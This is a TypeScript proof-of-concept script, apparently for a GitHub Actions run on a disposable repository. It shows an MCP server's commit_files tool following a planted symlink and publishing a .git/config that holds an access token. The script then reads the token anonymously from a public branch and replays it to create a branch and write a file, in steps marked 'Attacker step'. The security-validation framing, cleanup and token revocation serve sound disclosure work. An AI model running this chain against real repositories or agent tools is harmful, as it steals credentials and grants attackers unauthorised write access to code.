import { spawn } from "node:child_process";
import { mkdirSync, symlinkSync, writeFileSync } from "node:fs";
import { join } from "node:path";

const repository = process.env.GITHUB_REPOSITORY;
const token = process.env.TEST_GITHUB_TOKEN;
const source = process.env.TEST_ACTION_SOURCE;
const runId = process.env.GITHUB_RUN_ID;
const runnerTemp = process.env.RUNNER_TEMP;
if (!repository || !token || !source || !runId || !runnerTemp) {
  throw new Error("Missing required test environment");
}
if (!/^[^/]+\/[^/]+$/.test(repository)) throw new Error("Invalid repository");
const [owner, repo] = repository.split("/") as [string, string];
const api = "https://api.github.com";
const leakedBranch = `symlink-proof-${runId}`;
const replayBranch = `attacker-replay-${runId}`;
const negativeBranch = `invalid-token-control-${runId}`;
const root = join(runnerTemp, "live-checkout");
const evidence: Record<string, unknown> = {
  sourceCommit: "4411a9e9b0283becf4b924f7bce360fd7756c78c",
  repository,
  runUrl: `${process.env.GITHUB_SERVER_URL}/${repository}/actions/runs/${runId}`,
  leakedBranch,
  replayBranch,
  platform: process.platform,
  startedAt: new Date().toISOString(),
};

mkdirSync(join(root, ".git"), { recursive: true });
writeFileSync(
  join(root, ".git/config"),
  `[remote "origin"]\n\turl = https://x-access-token:${token}@github.com/${repository}.git\n`,
);
symlinkSync(".git", join(root, "leak"), "dir");

const child = spawn(process.execPath, [source], {
  env: {
    ...process.env,
    GITHUB_API_URL: api,
    GITHUB_TOKEN: token,
    REPO_OWNER: owner,
    REPO_NAME: repo,
    BRANCH_NAME: leakedBranch,
    BASE_BRANCH: "main",
    REPO_DIR: root,
  },
  stdio: ["pipe", "pipe", "pipe"],
});
let stdout = "";
let stderr = "";
const pending = new Map<number, (message: any) => void>();
child.stdout.on("data", (chunk) => {
  stdout += chunk.toString();
  let newline;
  while ((newline = stdout.indexOf("\n")) >= 0) {
    const line = stdout.slice(0, newline).trim();
    stdout = stdout.slice(newline + 1);
    if (!line) continue;
    try {
      const message = JSON.parse(line);
      if (message.id !== undefined && pending.has(message.id)) {
        pending.get(message.id)!(message);
        pending.delete(message.id);
      }
    } catch {
      console.log("Non-protocol server log:", line.replaceAll(token, "<redacted-test-token>"));
    }
  }
});
child.stderr.on("data", (chunk) => { stderr += chunk.toString(); });

function call(id: number, method: string, params: unknown): Promise<any> {
  return new Promise((resolveCall, reject) => {
    const timer = setTimeout(() => {
      pending.delete(id);
      reject(new Error(`Timed out: ${method}`));
    }, 30000);
    pending.set(id, (message) => {
      clearTimeout(timer);
      resolveCall(message);
    });
    child.stdin.write(JSON.stringify({ jsonrpc: "2.0", id, method, params }) + "\n");
  });
}

function redact(value: unknown): string {
  return JSON.stringify(value, null, 2).replaceAll(token, "<redacted-test-token>");
}
function saveEvidence() {
  evidence.finishedAt = new Date().toISOString();
  writeFileSync("live-result.json", redact(evidence));
  console.log(redact(evidence));
}
function headers(auth?: string): Record<string, string> {
  return {
    accept: "application/vnd.github+json",
    "content-type": "application/json",
    "user-agent": "disposable-symlink-security-validation",
    "x-github-api-version": "2022-11-28",
    ...(auth ? { authorization: `Bearer ${auth}` } : {}),
  };
}
async function consume(response: Response): Promise<any> {
  const text = await response.text();
  try { return JSON.parse(text); } catch { return {}; }
}

let stolenToken = "";
let mainSha = "";
let replayBranchCreated = false;
let primaryError: unknown;
try {
  await call(1, "initialize", {
    protocolVersion: "2024-11-05",
    capabilities: {},
    clientInfo: { name: "live-local-proof", version: "1" },
  });
  child.stdin.write(JSON.stringify({ jsonrpc: "2.0", method: "notifications/initialized" }) + "\n");
  const mcpResult = await call(2, "tools/call", {
    name: "commit_files",
    arguments: {
      files: ["leak/config"],
      message: "test: validate symlink target handling",
    },
  });
  evidence.mcpResult = mcpResult;
  child.kill();
  if (mcpResult.error) throw new Error(`commit_files failed: ${mcpResult.error}`);

  // Attacker step 1: read the newly committed file without any credentials.
  const fileUrl = `https://raw.githubusercontent.com/${repository}/${leakedBranch}/leak/config`;
  const publicResponse = await fetch(fileUrl, { cache: "no-store" });
  const publicText = await publicResponse.text();
  stolenToken = publicText.match(/x-access-token:([^@]+)@/)?.[1] ?? "";
  evidence.publicRead = {
    url: fileUrl,
    status: publicResponse.status,
    credentialPresent: publicText.includes(token),
  };
  evidence.tokenRecoveredFromUnauthenticatedRead = stolenToken === token;
  if (stolenToken !== token) throw new Error("Public read did not recover the test credential");

  const refsUrl = `${api}/repos/${repository}/git/refs`;
  const mainResponse = await fetch(`${refsUrl}/heads/main`, { headers: headers() });
  const mainBody = await consume(mainResponse);
  evidence.unauthenticatedDefaultBranchReadStatus = mainResponse.status;
  mainSha = mainBody.object?.sha ?? "";
  if (!mainSha) throw new Error("Could not read the disposable repository's main SHA");

  // Negative control: an unrelated credential must not create a branch.
  const negative = await fetch(refsUrl, {
    method: "POST",
    headers: headers("definitely-invalid-test-token"),
    body: JSON.stringify({ ref: `refs/heads/${negativeBranch}`, sha: mainSha }),
  });
  await consume(negative);
  evidence.invalidTokenBranchCreationStatus = negative.status;

  // Attacker step 2: use only the parsed public credential to create a new branch.
  const replayRef = await fetch(refsUrl, {
    method: "POST",
    headers: headers(stolenToken),
    body: JSON.stringify({ ref: `refs/heads/${replayBranch}`, sha: mainSha }),
  });
  const replayRefBody = await consume(replayRef);
  replayBranchCreated = replayRef.status === 201;
  evidence.stolenTokenBranchCreation = {
    status: replayRef.status,
    ref: replayRefBody.ref,
    url: `${process.env.GITHUB_SERVER_URL}/${repository}/tree/${replayBranch}`,
  };

  // Attacker step 3: write a file to that independent branch, outside the MCP tool.
  const replayFileUrl = `${api}/repos/${repository}/contents/replay-proof.txt`;
  const replayFile = await fetch(replayFileUrl, {
    method: "PUT",
    headers: headers(stolenToken),
    body: JSON.stringify({
      message: "test: independent write with publicly recovered token",
      content: Buffer.from(
        "This file was written by an independent API client using only the token parsed from the public leak branch.\n",
      ).toString("base64"),
      branch: replayBranch,
    }),
  });
  const replayFileBody = await consume(replayFile);
  evidence.stolenTokenFileWrite = {
    status: replayFile.status,
    url: replayFileBody.content?.html_url,
  };

  const cleanupReplay = await fetch(`${refsUrl}/heads/${replayBranch}`, {
    method: "DELETE",
    headers: headers(stolenToken),
  });
  await consume(cleanupReplay);
  evidence.replayBranchCleanupStatus = cleanupReplay.status;
  replayBranchCreated = cleanupReplay.status !== 204;

  evidence.success =
    publicResponse.status === 200 &&
    stolenToken === token &&
    negative.status === 401 &&
    replayRef.status === 201 &&
    replayFile.status === 201 &&
    cleanupReplay.status === 204;
} catch (error) {
  primaryError = error;
  evidence.error = error instanceof Error ? error.message : String(error);
  evidence.partialStderr = stderr.replaceAll(token, "<redacted-test-token>").slice(-8000);
} finally {
  child.kill();
  if (replayBranchCreated) {
    const cleanupReplay = await fetch(`${api}/repos/${repository}/git/refs/heads/${replayBranch}`, {
      method: "DELETE",
      headers: headers(token),
    });
    await consume(cleanupReplay);
    evidence.replayBranchFailureCleanupStatus = cleanupReplay.status;
  }

  // Always revoke the disposable installation token, including on earlier failure.
  if (stolenToken || token) {
    const revoke = await fetch(`${api}/installation/token`, {
      method: "DELETE",
      headers: headers(token),
    });
    await consume(revoke);
    evidence.revocationStatus = revoke.status;

    if (mainSha) {
      const revocationCheckBranch = `revocation-check-${runId}`;
      const afterRevoke = await fetch(`${api}/repos/${repository}/git/refs`, {
        method: "POST",
        headers: headers(stolenToken || token),
        body: JSON.stringify({ ref: `refs/heads/${revocationCheckBranch}`, sha: mainSha }),
      });
      await consume(afterRevoke);
      evidence.afterRevocationBranchCreationStatus = afterRevoke.status;
      evidence.revocationVerified = revoke.status === 204 && afterRevoke.status === 401;
      if (afterRevoke.status === 201) {
        const cleanupRevocationCheck = await fetch(
          `${api}/repos/${repository}/git/refs/heads/${revocationCheckBranch}`,
          { method: "DELETE", headers: headers(stolenToken || token) },
        );
        await consume(cleanupRevocationCheck);
        evidence.revocationCheckBranchCleanupStatus = cleanupRevocationCheck.status;
      }
    }
  }
  saveEvidence();
}

if (primaryError) throw primaryError;
if (evidence.success !== true || evidence.revocationVerified !== true) {
  throw new Error("Live chain or revocation verification did not meet expected checks");
}
